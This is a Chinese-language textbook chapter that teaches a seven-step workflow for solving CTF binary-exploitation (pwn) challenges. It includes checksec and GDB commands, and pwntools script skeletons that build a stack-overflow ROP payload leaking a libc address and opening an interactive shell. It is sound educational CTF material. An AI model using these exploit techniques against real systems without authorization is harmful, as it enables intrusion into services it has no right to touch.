# 第 33 章 CTF 解题工作流

> **本章目标**：掌握拿到一道 pwn 题后的标准动作序列，做到不慌、不跳步、每一步都有明确产出。

## 33.1 为什么要固定流程

pwn 题的难点很少来自「想不到那个巧妙技巧」，更多来自**跳过了一步就直接往下猜**：没看保护就写 payload，没确认漏洞位置就开始构造 ROP，没对齐栈就怀疑 payload 错了。

固定流程的意义在于：把「我现在该做什么」从思考问题变成执行问题。

## 33.2 标准七步

![CTF 解题七步工作流](../images/41-ctf-solve-flow.svg)

**图 33-1 从拿到题到提交 flag 的七个步骤**

### 第 1 步：信息收集

```bash
$ file ./pwn
$ checksec --file=./pwn
$ ldd ./pwn
$ readelf -h ./pwn | head -20
```

要记下的事实：

| 事实 | 从哪看 | 影响 |
| --- | --- | --- |
| 架构 | file / readelf | x86-64 与 aarch64 的利用方式不同 |
| 位数与端序 | file | 决定指针宽度与字节序 |
| NX | checksec | 能否在栈上执行 shellcode |
| PIE | checksec | 是否需要泄露二进制基址 |
| Canary | checksec | 是否需要先泄露 canary |
| RELRO | checksec | 能否覆写 GOT |
| 依赖库 | ldd | 用哪个版本的 libc 算偏移 |

> **要点**：checksec 输出里 RELRO 写着 Partial 意味着 GOT 可写，写着 Full 意味着不能靠改 GOT。

### 第 2 步：静态分析

用 objdump / Ghidra / IDA 找出：

- 入口逻辑：程序读了多少输入、输入到哪里；
- 危险函数：read / gets / system / printf / strcpy；
- 关键变量：缓冲区大小、长度变量、指针；
- 有没有明显的「给你 shell」的隐藏路径（有些题直接藏了 system 调用）。

### 第 3 步：动态分析

在 GDB 里确认静态分析得到的关键假设：

```gdb
(gdb) b *main
(gdb) run
(gdb) disas main
(gdb) x/20gx $rbp-0x40      # 看栈上的缓冲区
(gdb) p/x &buf
(gdb) info proc mappings
```

至少要确认三件事：**输入确实写进了你怀疑的缓冲区**、**缓冲区距离返回地址有多远**、**你的输入不会提前被截断**。

### 第 4 步：判断漏洞类型

把观察到的现象归到第二部分的某一类：

| 现象 | 可能的漏洞 | 对应章节 |
| --- | --- | --- |
| 输入长于缓冲区后崩溃在 ret | 栈溢出 | 第 9 章 |
| 崩在 libc 的 free/malloc 里 | 堆元数据破坏 / UAF | 第 10、22 章 |
| 程序按你的输入打印出奇怪数字 | 格式化字符串 | 第 14 章 |
| 崩在地址 0x0 | 空指针解引用 | 第 12 章 |
| 输入长度检查形同虚设 | 整数溢出 / 截断 | 第 11 章 |

### 第 5 步：设计利用

动手前先写清楚三件事：

1. **要达成什么**：拿到 shell，还是泄露一个地址，还是任意写？
2. **需要先拿到什么**：canary？libc 地址？二进制基址？
3. **拿到的顺序**：泄露和利用能不能在一次交互里完成？如果不能，就拆成两轮。

### 第 6 步：本地验证

```python
from pwn import *
context.arch = 'amd64'
context.log_level = 'debug'

elf = ELF('./pwn')
libc = ELF('./libc.so.6')

offset = 72                    # 用 cyclic / cyclic_find 定位，不要手算
payload  = b'A' * offset
payload += p64(elf.plt['puts'])
payload += p64(elf.got['puts'])
payload += p64(elf.symbols['main'])

p = process('./pwn')
p.sendlineafter(b'name:', payload)
leaked = p.recvline().strip()
libc.address = int(leaked, 16) - libc.symbols['puts']
print(hex(libc.address))
```

> **要点**：context.log_level = 'debug' 是排查神器——它会打印你发送和接收的每一个字节。绝大多数「payload 没生效」的问题，看一眼日志就能定位。

### 第 7 步：远程提交

把本地脚本改成远程版：

```text
p = remote('host', port)
p.sendlineafter(b'name:', payload)
p.interactive()
```

远程常见差异：

- **libc 版本不同**：必须用目标环境泄漏出的地址来算偏移，不能用本地 libc；
- **地址不同**：PIE 和 ASLR 在远程同样生效，偏移逻辑不变；
- **交互协议不同**：有的题先要读一行菜单再选择功能，别把顺序搞反；
- **需要先解出 flag 的前半段**：有的题分两步给 flag。

## 33.3 卡住时的排查顺序

按这个顺序查，不要跳：

1. **崩溃在哪？** 用 gdb ./pwn，run 之后看 rip 停在哪。
   - 停在 mov rbp, rsp 附近 → 偏移算错了；
   - 停在 libc 里 → 栈没对齐，或 gadget 链断了；
   - 停在 __stack_chk_fail → canary 被改或没写对；
   - 停在 movaps → 典型的栈对齐问题，补一个 ret 试试。
2. **payload 真的送进去了吗？** 看 debug 日志的发送内容。
3. **libc 基址算对了吗？** 打印 hex(libc.address)，看看是不是一个合理的 0x7f 开头地址。
4. **栈是否 16 字节对齐？** 在调用 libc 函数前补一个 ret。
5. **gadget 链是否连续？** 用 ROPgadget --binary 确认每个地址真实存在且以 ret 结尾。

## 33.4 一个最小可用工作流模板

把它存下来，每道题改几个变量就能用：

```python
# exp.py —— pwn 题脚本骨架
from pwn import *

context.arch = 'amd64'
context.log_level = 'debug'

HOST, PORT = '127.0.0.1', 1337

elf  = ELF('./pwn')
libc = ELF('./libc.so.6')          # 题目若提供

def leak(addr, last=''):
    p = process('./pwn')
    p.sendlineafter(b'name:', b'A' * offset + p64(elf.plt['puts']) + p64(addr) + p64(elf.symbols['main']))
    p.recvuntil(last)
    return p.recvline().strip()

def win():
    p = process('./pwn')
    p.sendlineafter(b'name:', payload)
    p.interactive()

# offset 由 cyclic_find(p.recv()) 实测得到
offset = 0        # 示意：换成你实测出来的偏移
payload = b'A' * offset
```

## 本章小结

- 固定七步流程：信息收集 → 静态分析 → 动态分析 → 判断漏洞类型 → 设计利用 → 本地验证 → 远程提交。
- 信息收集阶段必须记录：架构、NX、PIE、Canary、RELRO、依赖库，这六项决定后面所有选择。
- 设计利用前先写清楚「要达成什么、需要什么、顺序如何」，很多题必须拆成两轮交互。
- 卡住时按「崩溃位置 → 日志 → libc 基址 → 栈对齐 → gadget 链」的顺序排查，不要跳步。
- context.log_level = 'debug' 是最省时间的一行设置。

## 动手实践

1. 找一道栈溢出入门题，用本章流程走一遍完整流程，把每个步骤的命令记录到题解里。
2. 故意把 payload 的偏移写错，观察 GDB 停在什么位置，把这个崩溃特征写进你自己的排查清单。
3. 给你的脚本骨架补上远程连接分支，并在本地用 remote('127.0.0.1', 1337) 的形式测试一次。
4. 用 cyclic / cyclic_find 自动定位偏移，替换掉手算的偏移数字。
